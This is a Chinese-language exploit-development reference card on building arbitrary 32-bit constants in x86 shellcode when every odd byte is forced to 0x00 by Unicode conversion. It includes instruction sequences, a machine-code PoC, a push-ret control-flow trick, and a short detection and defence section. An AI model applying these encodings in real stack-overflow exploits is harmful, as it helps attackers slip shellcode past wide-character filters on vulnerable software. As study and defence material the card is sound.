---
id: binary-pwn-stack-unicode-null-interleaved-shellcode-constant-build-push-ret
title: Unicode（0x00 交替）约束 shellcode 的 32 位常量拼装：mov r32,0x??00??00 打底 + add r8,ch 补字节、push+dec esp+pop 字节移位、ah 加 0x100-x 归零、push eax;ret 转移
type: scenario
domain: binary
path: binary/pwn/stack
technique: unicode-null-interleaved-shellcode-constant-build-push-ret
tags:
- pwn
- stack-overflow
- shellcode
- unicode
- encoding-constraint
- x86
- arithmetic-encoding
- exploit-development
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1466
  verified_at: '2026-12-21T09:35:35+08:00'
  notes: 已对照原文（Possibilities 一节）核对：0x??00??00 打底（B_ 00 ?? 00 ??）、mov ecx,0xAA00XX00 经 CH 与 add r8,ch（add dl/al/ah,ch）补字节、0x12005678 例、mov eax,0xAA003400;push eax;dec esp;pop eax→0x003400?? 错位技巧到 0x12345678、0x12/0x56/0x34 三种归零办法、6A 00+pop 清零、push eax;ret（50 C3）控制流均与原文一致；PoC 机器码逐条核对（4C=dec esp、05=add eax,imm32、00 E8/EA/EC=add al/dl/ah,ch、B0 00、B9/BA）无误。卡内注明原文只到指令序列层面、交错流对齐在后续章节。dedup：自身自比外，仅与本篇姊妹卡 cosine 0.917/trigram 0.18（同源互补非同链），其余 unicode/受限 shellcode 卡为 related 或 new。未实测。
url: /docs/binary/pwn/stack/binary-pwn-stack-unicode-null-interleaved-shellcode-constant-build-push-ret/
draft: false
kb_aliases:
- Unicode 约束 shellcode 常量构造
- 0x00 交错立即数拼装
- add ah,ch 构造字节
- push dec esp pop 字节移位
- 无跳转控制流 push eax ret
- 受限立即数 32 位常量拼装
---

## 一句话结论

在「奇数位恒为 0x00」的 Unicode 约束下不能用 `mov r32, imm32` 装任意值：只能装 `0x??00??00` 形（`B_ 00 ?? 00 ??`）打底，再用 `mov ecx,0xAA00XX00` 把任意字节送进 CH、`add r8,ch` 补进 8 位寄存器；要 0x12345678 这类任意值就用 `mov eax,0xAA003400; push eax; dec esp; pop eax` 错位读出 0x003400?? 的骨架再补齐；某字节要 0x00 就少加对应分量或给 ah 加 0x100-x；没有跳转可用时用 `push eax; ret`（50 C3）转移控制流。

## 原理

- **打底**：`B_ 00 ?? 00 ??` 即 `mov r32, 0x??00??00`，imm32 的第 1、3 个字节必须为 0x00 —— 一次只能建立「第 0、2 字节为 0」的 32 位常量。
- **CH 通道**：`mov ecx,0xAA00XX00` 能把任意字节 XX 放进 CH（其立即数仍是 0x??00??00 形）；`00 __`（`add r8, r8`）形式的 `add dl,ch` / `add al,ch` / `add ah,ch` 就能把任意字节加进某个 8 位寄存器（0x00 opcode 正好落在奇位）。add 会改标志位，但此约束下本来也没有条件跳转可用。
- **第二字节为 0x00 的值**（原文例 0x12005678）：
  ```text
  mov edx,0x12005600   ; EDX=0x12005600
  mov ecx,0xAA007800   ; CH=0x78
  add dl,ch            ; EDX=0x12005678
  ```
- **任意 32 位值（含第 2 字节非 0）——栈错位技巧**：`push eax` 把 0xAA003400 压栈；`dec esp` 后 `pop eax` 从错位一字节的地址读 4 字节，得到 `0x003400??`（低字节来自栈上相邻的未知字节）；加 0x12005600 得 `0x123456??`；`mov al,0` 清低字节；`add al,ch`（CH=0x78）得 `0x12345678`：
  ```text
  mov eax,0xAA003400        ; EAX=0xAA003400
  push eax
  dec esp
  pop eax                   ; EAX=0x003400??
  add eax,0x12005600        ; EAX=0x123456??
  mov al,0x0                ; EAX=0x12345600
  mov ecx,0xAA007800
  add al,ch                 ; EAX=0x12345678
  ```
- **把某字节做成 0x00**：
  - 该字节本来来自某个加数（例如 0x12005600 里的 0x12）：不加那一份、只做 AH 部分（`mov ecx,0xAA005600; add ah,ch` 只加 0x56）即可让它保持 0x00；
  - 该字节已存在（如 AH=0x56）：加 `0x100-x` 进位归零——`mov ecx,0xAA00AA00; add ah,ch`（0x56+0xAA=0x100，AH=0x00）；
  - 想让骨架里的 0x34（0x003400?? 的第 2 字节）为 0x00：一开始就让 EAX=0（`push 0; pop eax`），而不是去拼这个字节；
  - 末字节（AL）要 0x00：省掉最后一行 `add al,ch`。
- **清零寄存器**：`push dword 0`（6A 00）+ `pop r32`；其他寄存器经 XCHG 与 EAX 互换后可套用同样构造。
- **控制流**：没有可用跳转时，`push eax; ret`（`50 C3`，两个单字节 opcode）把 EIP 设成 EAX 的值（假设目标地址在 EAX）；原文称「无计可施时」可用。
- 原文第一部分只给到指令序列层面；把上述序列真正排进「x 00」交错字节流还要处理奇偶对齐（每条指令起止必须让 0x00 落在奇位），该部分在原文后续章节。

## 触发条件

- 输入被 ASCII→Unicode 逐字节展开后溢出，shellcode 只能「偶位自由字节、奇位 0x00」（同 [[binary-pwn-stack-unicode-null-interleaved-shellcode-opcode-set-alignment]] 的前提）。
- 需要在寄存器里生成任意 32 位常量（地址、参数、系统调用号等），却没有可用的 `mul`/`mov imm32` 直装与相对跳转。
- 有 CH 可用：`mov ecx,0xAA00XX00` 可表达任意 XX；栈可写（push/dec esp/pop 技巧需要，调用时 EAX 须可被当临时寄存器）。

## 利用步骤

1. 用 `mov r32, 0x??00??00` 打底（`B_ 00 ?? 00 ??`）得到高、低字节为 0 的骨架。
2. 需要修正的字节用 `mov ecx,0xAA00XX00` + `add r8,ch` 补上（add dl,ch / add al,ch / add ah,ch）。
3. 第 2 字节也非 0 的任意值：`mov eax,imm; push eax; dec esp; pop eax` 错位取 `0x00xxxx??`，再 `add eax,0x??00??00` 和 `add al,ch` 补齐。
4. 需要某字节为 0x00：少加对应分量、改用起始 0、或给目标字节加 0x100-x（`mov ecx,0xAA00[0x100-x]00; add ah,ch`）。
5. 需要跳到 EAX 指向的地址：`push eax; ret`（50 C3）；目标在别的寄存器先 `xchg eax,r32`。
6. 清零寄存器：`6A 00` + `pop r32`。

## PoC

```text
; ---- 0x12345678 → EAX（原文完整例子）----
B8 00 34 00 AA     ; mov eax, 0xAA003400
50                 ; push eax
4C                 ; dec esp
58                 ; pop eax             ; EAX = 0x003400??
05 00 56 00 12     ; add eax, 0x12005600 ; EAX = 0x123456??
B0 00              ; mov al, 0x0         ; EAX = 0x12345600
B9 00 78 00 AA     ; mov ecx, 0xAA007800
00 E8              ; add al, ch          ; EAX = 0x12345678

; ---- 0x12005678 → EDX ----
BA 00 56 00 12     ; mov edx, 0x12005600
B9 00 78 00 AA     ; mov ecx, 0xAA007800
00 EA              ; add dl, ch          ; EDX = 0x12005678

; ---- 归零 / 清零 / 跳转 ----
B9 00 AA 00 AA     ; mov ecx, 0xAA00AA00
00 EC              ; add ah, ch          ; AH = 0x56+0xAA = 0x00
6A 00              ; push 0
58                 ; pop eax             ; eax = 0
50                 ; push eax
C3                 ; ret                 ; EIP = eax
```

注：上面按原文只给指令序列；真正写成「x 00」交错字节流时需自行补对齐（如让 `00 E8` 的 0x00 落在奇位）。

## 变体与关联

- [[binary-pwn-stack-unicode-null-interleaved-shellcode-opcode-set-alignment]] — 同一约束下的可用指令集清单与 04 00 / 双落点对齐滑行。
- [[binary-pwn-stack-win32-ascii-to-unicode-seh-venetian-alpha2]] — ASCII→Unicode 转换 + SEH 的实测路线（venetian 滑行、alpha2 编码）。
- 无空字节/受限字符 shellcode 的其他构造法：[[binary-pwn-arm32-thumb-execve-shellcode-null-free]]、[[binary-pwn-stack-win32-visible-char-custom-decoder-sub-push]]。

## 检测与防御

- 防御：同 Unicode 化溢出的通用防线——宽字符转换后按字符数校验长度、安全拷贝、/GS、SafeSEH、DEP、ASLR。
- 检测：输入/内存载荷呈「x 00」交错且含 `B8-BF 00 ?? 00 ??`、`05 00 ?? 00 ??`、`35 00 ?? 00 ??`、`68 00 ?? 00 ??` 等「立即数带固定 00」的 opcode 序列，或 `4C 58`（dec esp; pop）这类错位取栈指令，是此类手工受限 shellcode 的强特征；普通签名需按宽字符展开后再匹配。
- 审计：同 [[binary-pwn-stack-unicode-null-interleaved-shellcode-opcode-set-alignment]] 的「输入→宽字符→定长栈缓冲区拷贝」路径。
